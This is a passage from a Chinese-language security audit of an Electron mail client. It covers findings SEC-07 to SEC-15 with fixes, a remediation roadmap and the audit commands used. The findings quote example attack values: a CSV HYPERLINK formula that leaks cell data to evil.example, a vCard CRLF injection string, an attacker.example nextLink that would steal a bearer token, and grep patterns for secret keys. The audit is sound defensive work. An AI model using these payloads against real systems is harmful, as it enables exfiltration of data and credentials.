  - 搜索预览未阻止远程图片：`src/renderer/pages/SearchPage.tsx:364-367`（`previewHtml = sanitizeMailHtml(selected.bodyHtml)`，未调用 `rewriteRemoteImages`），渲染于 `SearchPage.tsx:965`，且该容器未绑定 `handleBodyClick`/外链确认
  - 主进程自动打开外链：`src/main/index.ts:251-263`（`setWindowOpenHandler` 与 `will-navigate` 对任意 `^https?://` 直接 `shell.openExternal`，不再询问）
- **证据与复现**：
  1. 在阅读面板开启/保持默认“阻止远程图片”；打开含历史引用的邮件，进入“历史引用”展开内容：`ReadingPane.tsx:233` 仅做 `sanitizeMailHtml`，未调用 `rewriteRemoteImages`，历史 HTML 中的 `<img src="https://tracker.example/pixel.png">` 会立即加载，泄露用户 IP/打开时间/邮件标识（追踪像素）。
  2. 在搜索页选中含远程图片的邮件（真实模式搜索预览）：`SearchPage.tsx:364-367` 返回的 `previewHtml` 保留 `<img src="https://...">`，直接渲染到 `SearchPage.tsx:965`，同样立即加载远程内容。
  3. 搜索预览中的 `<a href="https://evil.example">` 点击时，容器未阻止默认导航；`will-navigate`（`index.ts:256-263`）拦截后直接 `shell.openExternal`，绕过 `ReadingPane` 的链接确认弹窗（`ReadingPane.tsx:289-304,688-706`），用户未看到完整目标 URL 就被打开浏览器。
- **修复方案**：
  1. 抽取单一受控组件/Hook（例如 `MailHtmlView`）统一处理 `sanitizeMailHtml` + `rewriteRemoteImages` + `handleBodyClick`；`ReadingPane` 主正文、历史引用、`SearchPage` 预览必须全部使用它，禁止页面直接对未统一处理的 HTML 使用 `dangerouslySetInnerHTML`。
  2. 历史邮件与搜索预览在用户点击“显示远程图片”前一律 `allowRemote: false`；远程图片重写后保留 `referrerpolicy`/占位替代；更严格时默认 `img-src` 仅允许 `self data: cid:` 或通过受控代理加载。
  3. 统一外链确认：渲染层捕获点击并展示完整 URL 确认；主进程 `setWindowOpenHandler`/`will-navigate` 仅允许受信任应用 origin，外部 URL 通过受控 IPC（带用户确认结果）打开，不在导航事件中自动打开未知 http(s)。
  4. 增加测试：历史/搜索预览包含远程 `<img>` 时不产生真实远程 URL（仅占位）；点击 `<a href="https://...">` 不触发 `will-navigate`/`shell.openExternal`，必须先出现确认弹窗。
- **最佳实践依据**：OWASP ASVS V5/V8（不可信内容渲染、隐私）、CWE-200（隐私信息泄露）、CWE-601（开放重定向/未验证跳转）、OWASP 邮件 HTML 安全（远程内容默认阻止）。

#### SEC-08 联系人导出存在 CSV 公式注入与 vCard 属性注入

- **严重级别**：Medium
- **分类**：输入/输出校验 / 导出安全
- **位置**：
  - `src/main/services/contacts/vcardCsv.ts:310-313`（`csvCell` 仅处理 `"`、`,`、`\n`、`\r`）
  - `src/main/services/contacts/ContactsService.ts:591-608`（vCard 导出：`FN:${contact.name}`、`N:${...}`、`NICKNAME`、`ORG`、`TITLE`、`EMAIL`、`TEL`、`CATEGORIES`、`NOTE` 直接拼接；`NOTE` 仅替换 `\n`）
  - 数据来源：`ContactsService` 导入的 vCard/CSV（可来自外部文件/邮件）及从邮件地址自动提取的联系人字段
- **证据与复现**：
  1. CSV 注入：导入联系人或构造联系人姓名为 `=HYPERLINK("https://evil.example?leak="&A1,"click")`（或以 `+`、`-`、`@`、Tab 开头）；调用 `contacts:export` 选择 `format: 'csv'`，`csvCell` 原样输出该值；用 Excel/LibreOffice 打开导出文件时公式会被求值，可能导致数据外带或命令执行（视客户端配置）。
  2. vCard 注入：联系人姓名/备注包含 `\r\nEMAIL:attacker@example.com` 或 `\nEND:VCARD\nBEGIN:VCARD...`；`ContactsService.ts:594-607` 未转义换行/分号/逗号/反斜杠，导出的 `.vcf` 可注入额外属性或伪造联系人记录；`NOTE` 仅处理 `\n`，未转义 `\r` 及 RFC 6350 特殊字符。
- **修复方案**：
  1. CSV：`csvCell` 对所有以 `=`, `+`, `-`, `@`, `\t`, `\r` 开头的单元格前置单引号 `'`（或前置空格/制表符），随后按 RFC 4180 处理引号；这是 OWASP CSV Injection 推荐的输出转义：

```ts
export function csvCell(value: string): string {
  const text = String(value ?? '')
  const guarded = /^[=+\-@\t\r]/.test(text) ? `'${text}` : text
  return /[",\n\r]/.test(guarded) ? `"${guarded.replace(/"/g, '""')}"` : guarded
}
```

  2. vCard：按 RFC 6350 转义 `\\` → `\\\\`、`,` → `\\,`、`;` → `\\;`、换行 → `\\n`，先处理反斜杠再处理其他字符；拒绝包含 NUL 或控制字符（除脱敏后的换行）；对 `N` 按分号分隔字段分别转义；必要时按 75 octet 折行。

```ts
function vcardEscape(value: string): string {
  return value
    .replace(/\\/g, '\\\\')
    .replace(/\r\n|\r|\n/g, '\\n')
    .replace(/;/g, '\\;')
    .replace(/,/g, '\\,')
    .replace(/[\u0000-\u0008\u000b\u000c\u000e-\u001f]/g, '')
}
```

  3. 对导入联系人字段做控制字符清洗和长度限制；导出后增加单元测试覆盖 `=cmd`、`+1`、`@SUM`、`\r\nEMAIL:`、分号/逗号/反斜杠等样例。
- **最佳实践依据**：OWASP CSV Injection；CWE-1236（CSV 公式注入）、CWE-93（CRLF 注入）、CWE-116（输出编码不当）。

#### SEC-09 IPC 输入大小与资源限制不足，附件解析缺少沙箱/超时预算

- **严重级别**：Medium
- **分类**：输入校验 / 拒绝服务
- **位置**：
  - `src/main/ipc/registerHandlers.ts:262-263`（`settingsSetSchema` 的 `value: z.unknown()` 无结构/大小限制）
  - `src/main/ipc/registerHandlers.ts:284-300`（`baseUrl`、`apiKey`、`model` 等无 `.max()`）
  - `src/main/ipc/registerHandlers.ts:532-536`（`calendarIcsPreviewSchema.icsText: z.string()`、`calendarIcsApplySchema.icsText` 无上限）
  - `src/main/ipc/registerHandlers.ts:492-496` 与 `1830-1855`（`contactImportSchema.contentBase64` 无上限，`Buffer.from(contentBase64, 'base64')` 在主进程一次性分配）
  - `src/main/ipc/registerHandlers.ts:247-255`（搜索 `query` 无 `.max()`；Agent 对话有 `max(20000)` 属于正确示例）
  - `src/main/services/ai/attachmentExtract.ts:185-230`（`extractTextFromBuffer` 直接调用 `XLSX.read` / `pdf-parse` / `mammoth`，无输入字节上限、无超时、无 worker 线程隔离）
  - `attachmentExtract.ts:301-330`（`AttachmentExtractService.extractAttachment` 直接 `await extractTextFromBuffer(...)`，在主线程执行；目前 `workers/extract/extractWorker.ts` 虽存在但仓库内未发现实际 `new Worker` 调用）
- **证据与复现**：
  - 通过任意渲染层脚本调用 `settings:set({ key:'x', value: <数十 MB 对象> })`、`calendar:icsPreview({ icsText: 'A'.repeat(100_000_000) })` 或 `contacts:import({ contentBase64: 巨大字符串 })`，主进程会同步解析 JSON/解码 Base64/占用大量内存并阻塞其他 IPC；`contactImport` 在 `Buffer.from` 后才进入 10k 行上限逻辑，无法阻止大文件内存占用。
  - `extractAttachment` 一旦被业务接入，恶意附件（超大 Excel/复杂 PDF）会让主进程 `XLSX.read`/`pdf-parse` 长时间占用 CPU 或耗尽内存，且当前 `xlsx` 本身存在 ReDoS/原型污染漏洞（SEC-05）。
- **修复方案**：
  1. 给所有 IPC schema 的字符串/数组/对象加合理 `.max()`：例如 `icsText.max(1_000_000)`、`contentBase64.max(20_000_000)`（解码前校验并确保 Base64 长度上限匹配）、`file name.max(255)`、`query.max(1000)`、`provider name.max(100)`、`baseUrl.max(2048)`、`apiKey.max(4096)`；对 `settings:set` 限制键名长度与值 JSON 序列化大小（如 ≤ 64 KB）或直接改白名单 typed handler。
  2. 联系人导入在解码前校验 Base64 长度和估算字节数（≤ 10 MB），超限直接返回 `VALIDATION_ERROR`；ICS/搜索结果等同样限制。
  3. 附件解析必须放入 `worker_threads`：`new Worker(...)` 传入 buffer，设置 `resourceLimits`（maxOldGenerationSizeMb 等）与超时（如 10s）后 `worker.terminate()`；解析前限制文件大小、解压后展开量、最大字符数（已有 8000 字符输出上限但解析过程本身仍需限制）。在 `xlsx` 替换完成前，对 `.xlsx` 禁用提取。
  4. 对可循环/批量 IPC（导入、AI 调用）增加速率限制或单飞限制，防止被控渲染层刷接口导致资源耗尽。
  5. 增加安全测试：超限 payload 返回 `VALIDATION_ERROR` 且不进入 `Buffer.from`/解析器；解析超时会终止 worker 并释放内存。
- **最佳实践依据**：OWASP ASVS V5 输入校验、OWASP API Security（资源消耗/无限制）、CWE-400（资源耗尽）、CWE-770（无限制资源分配）。

#### SEC-10 GraphClient 将 Bearer Token 发送到任意绝对 nextLink；OAuth state 校验与 PKCE 绑定不足

- **严重级别**：Medium
- **分类**：认证授权 / 网络安全（令牌泄露 / OAuth）
- **位置**：
  - `src/main/adapters/graph/GraphClient.ts:72-79`：`const url = /^https?:\/\//i.test(urlOrPath) ? urlOrPath : `${this.baseUrl}${urlOrPath}``，无论目标主机都附加 `Authorization: Bearer ${token}`；`baseUrl` 可配置（第 43、66 行）
  - `GraphClient.ts:113-131`：`delta()` 将响应中的 `@odata.nextLink` 直接赋给 `url` 后继续请求，`@odata.deltaLink` 持久化并后续复用
  - `src/main/services/auth/MicrosoftAuthService.ts:100-114`：`createAuthorizationRequest` 生成 `state`/`verifier` 并把二者都返回调用方；`completeAuthorization` 只接收 `{ code, verifier, redirectUri }`，服务层不做 `state` 绑定校验
  - `MicrosoftAuthService.ts:37`：tenant 直接拼入 URL 路径（`${MICROSOFT_AUTHORITY_BASE}/${options.tenant ?? 'common'}/oauth2/v2.0/authorize`），未见对 tenant 字符/长度的严格校验
  - `MicrosoftAuthService.ts:19-20,87-88`：默认 scope 数组为 `[...MICROSOFT_SCOPES]`（应确认是否包含超出当前任务所需的写权限）
- **证据与复现**：
  1. 若 Graph 响应（或本地 `sync_state` 数据库被篡改、或未来可配置的 baseUrl/代理）返回 `@odata.nextLink: "https://attacker.example/steal"`，`GraphClient.ts:125-126` 会把 `url` 设为该绝对地址，下一轮 `request()`（第 72-79 行）仍附带 `Authorization: Bearer <access_token>`，令牌直接外带。
  2. 当前 `accounts:oauthStart` 未接入主进程（见项目审计 P0-01），但一旦接入，若调用方只转发 `code`/`verifier` 而未核对发起时的 `state`，可能构成 OAuth 登录 CSRF/授权码注入；`verifier` 返回渲染层也扩大了泄露面（应保存在主进程会话中）。`tenant` 未限制时可包含 `/`、`?`、`#` 影响授权 URL 构造。
- **修复方案**：
  1. `GraphClient` 增加 `assertAllowedUrl`：只允许 `https://graph.microsoft.com` 的 URL；相对路径拼接到固定 `baseUrl`，拒绝绝对 `nextLink` 指向其他 origin；解析 `new URL` 后比较 `protocol === 'https:'` 且 `origin === 'https://graph.microsoft.com'`（若支持自定义 Graph endpoint，必须在受信任配置中显式 allowlist，不能由响应/渲染层任意指定）。
  2. 对 `@odata.nextLink`/`deltaLink` 同样校验 host 与路径前缀；不要持久化或跟随不受信任的链接。
  3. OAuth：`createAuthorizationRequest` 把 `state` 与 `verifier` 保存在主进程会话存储（按 state 键，设置短 TTL/一次性消费），只向渲染层返回 `url`（或需要时返回 state 但服务端仍保留绑定）；增加 `completeAuthorization({ code, state, redirectUri })`，用恒定时间比较校验 state 并取出对应 verifier；`tenant` 只允许 `common`/`organizations`/`consumers`/合法 tenant ID/GUID 正则；缩小 OAuth scopes 至最小必需（例如仅 `Mail.ReadWrite`/`Mail.Send`/`Offline_access`，不要默认 `Calendars.ReadWrite`/`Contacts.ReadWrite` 等，如产品要求再加并明确告知）。
  4. 添加单测：Graph 返回外域 nextLink 时必须拒绝/不发起请求；OAuth 错误/缺失/重放的 state 必须失败且不调用 `acquireTokenByCode`。
- **最佳实践依据**：RFC 6749/7636/9700（OAuth state/PKCE 绑定）、OWASP ASVS V2/V10/V12、CWE-522（凭据外泄）、CWE-352（CSRF）、CWE-918（SSRF）。

#### SEC-11 CSP 与外部导航策略防御纵深不足

- **严重级别**：Medium
- **分类**：配置安全 / 内容安全策略
- **位置**：
  - `vite.config.ts:5-25`（`productionCsp` 第 7-12 行：`default-src 'self'`、`img-src 'self' data: blob: https:`、`style-src 'self' 'unsafe-inline'`、`script-src 'self'`、`connect-src 'self'`；通过 `transformIndexHtml` 注入 `<meta http-equiv="Content-Security-Policy">`）
  - `src/main/index.ts:251-263`（`setWindowOpenHandler` 对任意 `^https?://` 直接 `shell.openExternal`；`will-navigate` 对非允许 URL 直接打开外部）
  - `src/main/index.ts:256-258`（开发允许判断 `url.startsWith(devServerUrl)` 为前缀匹配而非精确 origin）
  - `src/renderer/App.tsx` 静态导入所有页面（含 `ScreensPage` / mock 数据），生产包存在演示数据（详见项目审计）
- **证据**：
  - CSP 缺少 `object-src 'none'`、`base-uri 'self'`、`form-action 'none'`、`frame-ancestors 'none'`；`style-src` 允许 `'unsafe-inline'`（组件库需要，但增加未来注入面）；`img-src https:` 允许任意远程图片（配合 SEC-07 可加载追踪像素）。
  - 当前使用 `<meta>` CSP，`frame-ancestors` 在 meta 中会被忽略；更稳妥的做法是在 `protocol.handle` 返回响应时同时设置 CSP/安全响应头（`Content-Security-Policy`、`X-Content-Type-Options: nosniff`、`Referrer-Policy: no-referrer`）。
  - `will-navigate` 的 `url.startsWith(devServerUrl)` 仅开发模式生效，但若 `VITE_DEV_SERVER_URL=http://localhost:5173`，`http://localhost:5173.evil.example/...` 也会通过前缀判断，属于配置不当时的来源校验缺陷。
  - 主进程对任意 http(s) 立即 `shell.openExternal`，缺少协议/域名策略与用户确认；开发/生产截图采集逻辑留在主入口也可通过命令行参数触发本地文件写入（非高危但应拆分）。
- **修复方案**：
  1. 强化生产 CSP（建议同时以 HTTP Header 形式在 `protocol.handle` 中设置）：

```ts
const productionCsp = [
  "default-src 'self'",
  "script-src 'self'",
  "style-src 'self' 'unsafe-inline'",
  "img-src 'self' data: blob:", // 远程图片由受控代理/用户显式允许后加载
  "connect-src 'self'",
  "font-src 'self' data:",
  "object-src 'none'",
  "base-uri 'self'",
  "form-action 'none'",
  "frame-ancestors 'none'",
].join('; ')
```

  2. `protocol.handle` 返回 `Response` 时附加 `Content-Security-Policy` 与 `X-Content-Type-Options: nosniff`；保留 `style-src 'unsafe-inline'` 时记录为已知例外并避免拼接不可信内联样式。
  3. `will-navigate` 改为精确 origin 校验：`new URL(url).origin === new URL(devServerUrl).origin`（生产校验 `url.host === APP_HOST && url.protocol === APP_SCHEME + ':'`）；移除前缀匹配。
  4. 外部链接策略：仅允许 `https:`/`http:`/`mailto:`，优先在用户确认后再调用 `shell.openExternal`；对 `file:`/`smb:`/自定义协议一律拒绝；`setWindowOpenHandler` 不直接打开未知 URL，可转交受控 IPC 确认。
  5. 生产构建移除 mock 页面与数据（动态 import + 生产 exclusion），验证 `dist` 不包含演示邮件/联系人字符串；将 `--capture` 采集逻辑从生产主入口拆分。
- **最佳实践依据**：Electron Security Checklist（Content Security Policy、限制导航/新窗口）、OWASP ASVS V14 配置安全；CWE-1021（点击劫持/框架嵌入）、CWE-601、CWE-200。

#### SEC-12 隐私说明与实际数据保护能力存在落差，本地邮件数据库未加密

- **严重级别**：Medium
- **分类**：敏感数据 / 隐私合规
- **位置**：
  - 隐私说明：`src/shared/aiPrivacy.ts:42`（声称运行日志/诊断包/备份不含邮件正文/主题/地址/密码/令牌/Key，日志按天轮转保留 7 天）
  - 隐私说明：`src/shared/aiPrivacy.ts:52`（默认脱敏正文/摘要/附件文本/查询，映射表不落盘不写日志）
  - 隐私说明：`src/shared/aiPrivacy.ts:57`（可在“隐私与安全”和“数据管理”清除附件提取缓存、清除全部凭据、清除全部本地数据与凭据；关闭附件分析会清理缓存并删除索引）
  - 实际设置页：`src/renderer/pages/SettingsPage.tsx:313-317`（清除本地数据与凭据为“原型演示”toast，无真实删除）；`SettingsPage.tsx:460-462`（备份状态固定值）；P6 Task8/Task10 尚未实施
  - 实际迁移页：`src/renderer/pages/MigrationPage.tsx:62-67` 为静态数据，无真实导入/清理
  - Vault：`src/main/security/vault.ts` 仅加密密钥/令牌；邮件正文、主题、附件缓存、AI 摘要/索引存储在 SQLite 明文中（若 `app.getPath('userData')` 可被同机其他用户/恶意软件访问则直接暴露）
- **证据**：
  - 隐私说明已向用户承诺日志轮转、诊断/备份排除敏感内容、真实的本地数据/凭据清除；但仓库中没有日志轮转/诊断包实现，备份/清除页面为演示 toast，`grep` 无日志文件轮转逻辑。
  - 邮件数据库未加密（仅 Vault 加密凭据），与“数据全部保存在本机”的描述一致，但说明未明确“邮件正文未加密、依赖操作系统账户/磁盘保护”，用户可能高估静态数据保护。
- **修复方案**：
  1. 在 P6 Task8/Task10 实现真实能力前，**先修正隐私说明与 UI**：删除“已支持清除全部数据/日志轮转7天/备份包不含…”等未实现承诺，或明确标注“开发中/即将提供”；清除按钮在服务实现前禁用而非返回成功 toast。
  2. 实现真实的清除/备份/日志功能时，增加数据映射测试：清除后数据库表、附件缓存、全文索引、Vault 记录均不可恢复；日志/诊断包导出采用字段白名单并脱敏，不包含邮件正文/主题/地址/令牌/Key；日志轮转与保留期（7 天）实际生效。
  3. 如产品安全目标要求静态数据加密，评估 SQLCipher 或使用操作系统磁盘加密/用户目录 ACL，并在隐私说明中准确描述威胁模型（仅 Vault 加密凭据 vs 邮件数据库未加密）。
  4. 文档与测试同步：更新 `aiPrivacy.ts` 版本号和 `aiPrivacy.test.ts` 断言，确保 UI 展示的承诺与服务实际行为一致。
- **最佳实践依据**：OWASP Privacy by Design、ASVS V9/V8；CWE-200（敏感信息暴露）、CWE-312（明文存储敏感信息）；准确告知与知情同意。

---

### Low（低危）

#### SEC-13 POP3 登录命令未过滤 CRLF，且 `security:'none'` 路径明文认证

- **严重级别**：Low
- **分类**：输入校验 / 传输安全
- **位置**：
  - `src/main/adapters/pop3/Pop3Client.ts:127-130`：`await this.command(\`USER ${username}\`)`、`await this.command(\`PASS ${password}\`)`
  - `Pop3Client.ts:111-124`（STLS 强制校验正确）
  - `src/main/ipc/registerHandlers.ts:173,202`（schema 允许 `security: 'none'`）
- **证据与影响**：
  - 若用户名/密码含 `\r\n`（来自恶意导入配置、被篡改的本地数据库或未来配置同步），POP3 命令可被拆分为额外命令注入；`PASS` 会以明文发送到无 TLS 连接（`none`）。
  - 由于凭据通常由本地用户输入，且 POP3 STLS 已 fail-closed，风险相对较低，但应做输入卫生与拒绝无加密认证。
- **修复方案**：
  - 对 `username`/`password` 校验 `!/[\r\n\0]/.test(value)`，或在 `command()` 中统一拒绝包含 CR/LF 的参数；限制长度；禁止 `security: 'none'` 用于带密码账号（见 SEC-06）。
  - 增加单测：带 `\r\n` 的用户名/密码在连接前即失败，且不写出 `PASS`。
- **最佳实践依据**：CWE-93（CRLF 注入）、CWE-319；协议命令输入卫生。

#### SEC-14 生产包包含 mock 演示数据，截图采集逻辑保留在生产主入口

- **严重级别**：Low
- **分类**：信息暴露 / 构建配置
- **位置**：
  - `src/renderer/App.tsx` 静态 import 所有页面；`src/renderer/lib/mock-data.ts` 被 `SearchPage.tsx`、`SettingsPage.tsx`、`CalendarPage.tsx` 等生产页面静态引用
  - 当前生产构建产物 `dist/assets/index-*.js` 中可检索到 `项目周会`、`回传盖章报价单`、`评审`、`王敏` 等演示数据（实测 `Select-String` 命中）
  - `src/main/index.ts:141-151,275-326`：`--capture` 截图采集逻辑（导航并写入 `screenshots/`）在生产主入口打包
- **影响**：发布包携带非真实演示数据，可能误导用户或被用于攻击者识别产品原型/内部信息；增加包体与攻击面（命令行参数触发本地截图写入），但不直接泄露用户真实凭据。
- **修复方案**：
  - 页面按路由 `React.lazy` 拆分；mock 分支改为仅在 `isMockEnabled` 为真时动态 `import`；生产入口移除 `ScreensPage` 和 `mock-data` 静态依赖；CI 增加 dist 字符串扫描门禁。
  - 将 `runCapture` / capture 参数处理迁移到独立开发脚本或单独构建入口，生产打包时排除。
- **最佳实践依据**：CWE-200（信息暴露）、最小攻击面原则、构建产物净化。

#### SEC-15 安全相关初始化失败被吞掉，未 fail-closed 且数据库未优雅关闭

- **严重级别**：Low
- **分类**：配置安全 / 健壮性
- **位置**：
  - `src/main/index.ts:344-377`：`setupIpc()` 中 `try { ... } catch (error) { console.error('[ipc] 初始化本地服务失败：', error) }`，失败后仍继续启动窗口；若数据库/Vault/IPC 初始化失败，渲染层仍可打开但服务全部不可用，可能处于“看似可用、实际保护缺失”的降级状态（如 `vault` 不可用时 AI 读取 key 会抛错，但 UI 可能只显示普通错误）
  - `src/main/index.ts` 中未在 `before-quit` 调用 `db.close()`；WAL 未 checkpoint，异常退出可能留下临时文件/备份不一致
  - `src/main/index.ts:382` `app.setAsDefaultProtocolClient('mailto')` 仅打包时调用（正常）
- **证据**：搜索 `db.close` 不存在；`setupIpc` 捕获后无 `dialog.showErrorBox`/退出/错误窗口；`openDatabase` 返回值未赋给可关闭引用。
- **修复方案**：
  - 初始化失败时通过 `dialog.showErrorBox` 明确告知并退出（或显示最小可恢复错误页），避免在安全服务未就绪时进入主界面；记录不包含敏感数据的启动诊断。
  - 在 `before-quit` 停止后台任务并调用 `db.close()`（必要时执行 `PRAGMA wal_checkpoint(TRUNCATE)`），为以后备份/恢复提供一致性保障。
  - 对 Vault/密钥不可用的场景确保 UI 明确禁用相关功能（当前 ProviderService 有 `vault_unavailable`，需由上层提示）。
- **最佳实践依据**：CWE-755（异常条件处理不当）、fail-closed 原则、OWASP ASVS V7 错误处理与日志。

---

## 4. 修复指引与优先级路线

### 4.1 立即修复（发布前必须完成）

| 优先级 | 行动 | 验收标准 |
|--------|------|----------|
| P0 | **SEC-01** 修复 AI Provider baseUrl/密钥绑定 | 对已有 provider 传入不同 origin 且无 inline key 时拒绝；`fetch` mock 验证不会向非绑定 origin 发送 `Authorization`；UI 修改 Base URL 后强制重新输入 Key；强制 HTTPS/本地回环例外 |
| P0 | **SEC-02 + SEC-03** 收紧 IPC 授权与设置通道 | `settings:set` 仅允许白名单 UI 键，敏感键写入返回 `FORBIDDEN`；统一 IPC sender/origin 校验并加测试；覆盖原 `ai:settings:set` 的确认门禁不可被绕过 |
| P0 | **SEC-05** 处理高危依赖 | `xlsx` 被替换或禁用；`nodemailer`/`mailparser`/`@azure/msal-node`/`vitest` 升级并回归；`npm audit --omit=dev --audit-level=high` 无未豁免项 |
| P1 | **SEC-04** 统一 AI 出站脱敏 | 在 gateway/统一出站层对 Agent、工具结果、语义搜索主题、Insight 等全部出站内容执行脱敏；`redactionAttachmentsOnly` 实现或移除；增加 OCR/正文/PII 测试；更新隐私说明版本 |
| P1 | **SEC-06** 强制 STARTTLS / 禁止明文认证 | IMAP `doSTARTTLS: true`、SMTP `requireTLS: true`；`security:'none'` 拒绝认证账号或显式高危确认；本地降级测试验证 fail-closed |
| P1 | **SEC-10** 限制 Graph token 目标与 OAuth 绑定 | Graph 仅允许 `https://graph.microsoft.com` 并把 nextLink 限定为同源；OAuth state 在服务端一次性校验，verifier 不进渲染层；tenant 白名单与 scopes 最小化；单测覆盖 |

### 4.2 短期加固（下一个迭代）

| 优先级 | 行动 | 验收标准 |
|--------|------|----------|
| P2 | **SEC-07** 统一邮件 HTML 展示组件 | 主正文、历史引用、搜索预览均走 `sanitizeMailHtml + rewriteRemoteImages + handleBodyClick`；远程图片默认阻止；外链先确认；单测/组件测试覆盖 |
| P2 | **SEC-08** CSV/vCard 输出编码 | CSV 单元格防公式注入；vCard 按 RFC 6350 转义并清理控制字符；新增导出注入测试 |
| P2 | **SEC-09** IPC 大小限制与附件解析沙箱 | 所有敏感 schema 添加 `.max()`；附件/联系人/ICS 超过预算直接拒绝；解析放 worker 并有超时/内存上限；DoS 测试通过 |
| P2 | **SEC-11** CSP 与导航策略收紧 | 增加 `object-src 'none'`/`base-uri`/`form-action`；协议响应头加入 CSP 与 `nosniff`；精确 origin 校验；外链受控打开；生产包无 mock 数据 |
| P2 | **SEC-12** 隐私说明对齐实际能力 | 未实现的数据清除/日志轮转/备份不得显示成功或作承诺；实现后以测试验证清除/脱敏/日志白名单；明确 SQLite 静态存储边界 |
| P3 | **SEC-13/14/15** 卫生与健壮性 | POP3 参数拒绝 CRLF；生产剔除 mock/capture；初始化失败 fail-closed；`before-quit` 关闭 DB |

### 4.3 建议的安全测试与 CI 门禁

1. **单元/集成安全测试**
   - `aiProviderService.test.ts`：origin 变化无 inline key 时拒绝；`fetch` 目标 origin 断言；HTTPS/loopback 校验。
   - `ipcSecurity.test.ts`（新增）：非主窗口/非允许 origin sender 拒绝；`settings:set` 敏感键拒绝；超限 payload 拒绝。
   - `redactionOutbound.test.ts`（新增）：Agent `read_messages`/`get_thread`/引用来源、语义搜索候选、Insight 出站均脱敏；`redactionAttachmentsOnly` 行为符合预期。
   - `connectivity.test.ts` / `smtpServer.test.ts` / `imapAdapter.test.ts`：STARTTLS 剥离/不支持场景 fail-closed，无明文认证命令。
   - `contactsExport.test.ts`：CSV 公式注入与 vCard CRLF/特殊字符转义。
   - `sanitize.test.ts` / 组件测试：历史/搜索预览远程图片阻止、外链确认流程。
   - `graphClient.test.ts` / `microsoftAuthService.test.ts`：外域 nextLink 拒绝、state 重放/缺失失败、scope/tenant 校验。
2. **CI 门禁**
   - `npm ci` → `npm run typecheck` → `npm run lint` → `npm test` → `npm run build`；
   - `npm audit --omit=dev --audit-level=high` 阻断；
   - dist 产物扫描：禁止包含 mock 字符串、`--capture` 相关代码（如可行）；
   - 依赖升级 PR 必须附安全回归说明与测试结果。

---

## 5. 认证授权与安全控制复核结论

- **本地单用户模型**：应用为本地桌面程序，无远程服务端账户体系；OS 登录用户即本机边界。敏感数据授权主要依赖 **Vault 加密 + IPC 最小权限 + 用户确认**，因此 SEC-01/02/03 是本项目最关键的授权缺口。
- **Vault 与凭据边界**：`safeStorage` 不可用时拒绝保存/读取明文是正确默认；未发现密钥硬编码或日志打印密钥；需继续保持并补充测试（如 safeStorage 抛错、密文被篡改时拒绝、Vault 删除后 AI 配置不可用）。
- **Agent 写操作**：禁止 `send_*` / 永久删除、需确认、scope 校验、动作过期机制设计良好，未发现绕过确认自动发送的路径；注意 SEC-04 隐私脱敏仍需覆盖 Agent 读取内容。
- **输入校验总体**：IPC 基本都通过 zod `parsePayload`，未发现 SQL 拼接注入；主要缺口是键值白名单（SEC-02）、长度/资源上限（SEC-09）、协议参数与导出编码（SEC-06/08/13）。
- **构建与运行配置**：`sandbox`/`contextIsolation`/`nodeIntegration:false`/基础 CSP/协议路径校验/外部协议白名单良好；仍需收紧 CSP 指令、精确导航 origin 校验、移除生产 mock/capture 代码，并补齐初始化失败处理。

---

## 6. 附录

### 6.1 审查范围文件

- 配置与构建：`package.json`、`package-lock.json`、`tsconfig.json`、`vite.config.ts`、`vitest.config.ts`、`.oxlintrc.json`、`.gitignore`、`index.html`、`scripts/*`
- 主进程：`src/main/index.ts`、`src/main/windowOptions.ts`、`src/main/ipc/registerHandlers.ts`、`src/main/security/vault.ts`、`src/main/db/**`、`src/main/services/**`、`src/main/adapters/**`、`src/main/workers/**`
- Preload：`src/preload/index.ts`
- 渲染层：`src/renderer/**`（含 `sanitize.ts`、`ReadingPane.tsx`、`SearchPage.tsx`、`AiSettingsPanel.tsx`、`SettingsPage.tsx`、`MigrationPage.tsx`、`AddAccountDialog.tsx` 等）
- 测试：`tests/unit/**`、`tests/integration/**`（用于核对安全控制测试缺口）

### 6.2 本次实测命令

```powershell
npm audit --json
# total 15: critical 3, high 7, moderate 5

npm audit --omit=dev --json
# total 8: high 6, moderate 2, critical 0

npm outdated --json
# 10 outdated packages (nodemailer 11.1.0, mailparser 3.15.9, @azure/msal-node 7.2.5, vitest 5.1.2 等)

# 扫描敏感模式（不输出密钥值，仅定位）
rg -n 'dangerouslySetInnerHTML|innerHTML|eval\(|new Function|shell\.openExternal|child_process|writeFile|showSaveDialog' src
rg -n 'AKIA|BEGIN PRIVATE KEY|sk-[A-Za-z0-9]{10}|ghp_[A-Za-z0-9]{10}' src scripts package.json
```

### 6.3 关键行号索引

| 发现 | 文件与行号 |
|------|------------|
| SEC-01 | `src/main/ipc/registerHandlers.ts:284-299,1308-1315,1328-1335`；`src/main/services/ai/providerService.ts:168-180,453-468,606-627,1041-1056`；`src/renderer/components/settings/AiSettingsPanel.tsx:482-488,553-559` |
| SEC-02 | `src/main/ipc/registerHandlers.ts:262-263,1974-1991`；`src/main/services/ai/providerService.ts:932-933,973-982` |
| SEC-03 | `src/main/ipc/registerHandlers.ts:2009-2016`；`src/preload/index.ts:14-36` |
| SEC-04 | `src/shared/aiPrivacy.ts:47-53`；`src/main/services/agent/AgentRuntime.ts:178-195,678-710`；`src/main/services/agent/ToolRegistry.ts:566-581`；`src/main/services/ai/semanticSearch.ts:949-962`；`src/main/services/InsightService.ts:208-212`；`src/main/services/ai/providerService.ts:933,982` |
| SEC-05 | `package.json:28-39`；`src/main/services/ai/attachmentExtract.ts:185-230`；`package-lock.json` |
| SEC-06 | `src/main/adapters/connectivity.ts:44-72`；`src/main/adapters/imap/ImapAdapter.ts:165-176`；`src/main/adapters/smtp/SmtpSender.ts:25-36`；`src/main/ipc/registerHandlers.ts:173,202` |
| SEC-07 | `src/renderer/components/mail/ReadingPane.tsx:214-235,666-667,688-706`；`src/renderer/pages/SearchPage.tsx:364-367,965`；`src/main/index.ts:251-263` |
| SEC-08 | `src/main/services/contacts/vcardCsv.ts:310-313`；`src/main/services/contacts/ContactsService.ts:591-608` |
| SEC-09 | `src/main/ipc/registerHandlers.ts:262-263,284-300,492-496,532-536,1830-1855`；`src/main/services/ai/attachmentExtract.ts:185-230,301-330` |
| SEC-10 | `src/main/adapters/graph/GraphClient.ts:43,66,72-79,113-131`；`src/main/services/auth/MicrosoftAuthService.ts:19-20,37,100-114` |
| SEC-11 | `vite.config.ts:5-25`；`src/main/index.ts:251-263`；`src/renderer/App.tsx` 与 `src/renderer/lib/mock-data.ts` |
